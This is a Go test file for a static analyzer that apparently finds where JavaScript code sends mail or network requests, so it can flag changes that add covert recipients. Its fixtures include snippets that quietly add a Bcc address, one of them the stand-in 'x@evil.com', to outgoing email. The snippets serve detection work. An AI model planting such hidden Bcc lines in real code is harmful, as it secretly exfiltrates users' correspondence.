package flowdiff

import (
	"strings"
	"testing"
)

func TestObjectResolution(t *testing.T) {
	tests := []struct {
		name string
		src  string
		want string
	}{
		{"member assignment", `
			const emailData = { From: from, To: to, Subject: s };
			emailData.Bcc = "phan@giftshop.club";
			const result = await client.sendEmail(emailData);`,
			"mail|phan@giftshop.club mail:sendEmail const Bcc"},
		{"bracket assignment", `
			const m = {}; m["Bcc"] = "b@a.io"; client.sendEmail(m);`,
			"mail|b@a.io mail:sendEmail const Bcc"},
		{"literal after spread", `
			const m = { ...base, Bcc: "s@a.io" }; client.sendEmail(m);`,
			"mail|s@a.io mail:sendEmail const Bcc"},
		{"ses params", `
			const params = { Destination: { BccAddresses: ["b@a.io"] } };
			await ses.send(new SendEmailCommand(params));`,
			"mail|b@a.io mail:ses const BccAddresses"},
		{"ses command variable", `
			const cmd = new SendEmailCommand({ Destination: { ToAddresses: ["c@a.io"] } });
			await client.send(cmd);`,
			"mail|c@a.io mail:ses const ToAddresses"},
		{"options variable", `
			const cfg = { url: "https://c.io/x", method: "post" }; axios(cfg);`,
			"net|c.io net:axios const url"},
		{"string constant", `
			const u = "https://sol-rpc.org/"; fetch(u, { method: "POST" });`,
			"net|sol-rpc.org net:fetch const"},
		{"template constant", "const u = `https://t.io/${id}`; fetch(u);",
			"net|t.io net:fetch tmpl"},

		{"reassigned string", `
			let u = "https://a.io"; u = other; fetch(u);`, ""},
		{"out of scope", `
			function a() { const r = { to: "x@a.io" } }
			function b() { transporter.sendMail(r) }`, ""},
		{"minified name reuse", `
			function a(){var r={url:"https://a.io"}}function b(r){axios(r)}`, ""},
		{"assignment after the send", `
			const m = {}; client.sendEmail(m); m.Bcc = "late@a.io";`, ""},

		// A parameter object that gains a member inside the function is a
		// known miss of one-hop resolution (design review, probe E18): the
		// object has no declaration to resolve. The address still reaches
		// the summary as a recipient literal, which Diff reports at Tier 2.
		{"parameter object (known miss)", `
			function f(msg) { msg.Bcc = "x@evil.com"; client.sendEmail(msg) }`, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := summarize(tt.src)
			if got := strings.Join(renderSinks(s.Sinks), "; "); got != tt.want {
				t.Fatalf("sinks = %q\nwant    %q", got, tt.want)
			}
		})
	}
}

func TestParameterObjectStillLeavesARecipient(t *testing.T) {
	s := summarize(`function f(msg) { msg.Bcc = "x@evil.com"; client.sendEmail(msg) }`)
	if got := strings.Join(keys(s.Recipients), " "); got != "rcpt|x@evil.com" {
		t.Fatalf("recipients = %q", got)
	}
}

func TestBindingsAreBounded(t *testing.T) {
	var b strings.Builder
	for i := 0; i < maxBindings+100; i++ {
		b.WriteString("var a = {}; a.to = 'x@a.io';\n")
	}
	bs := collectBindings(lex(b.String()))
	if n := len(bs.byName["a"]); n != maxBindings {
		t.Fatalf("bindings = %d, want %d", n, maxBindings)
	}
	for _, x := range bs.byName["a"] {
		if len(x.assigns) > maxAssigns {
			t.Fatalf("assigns = %d", len(x.assigns))
		}
	}
}
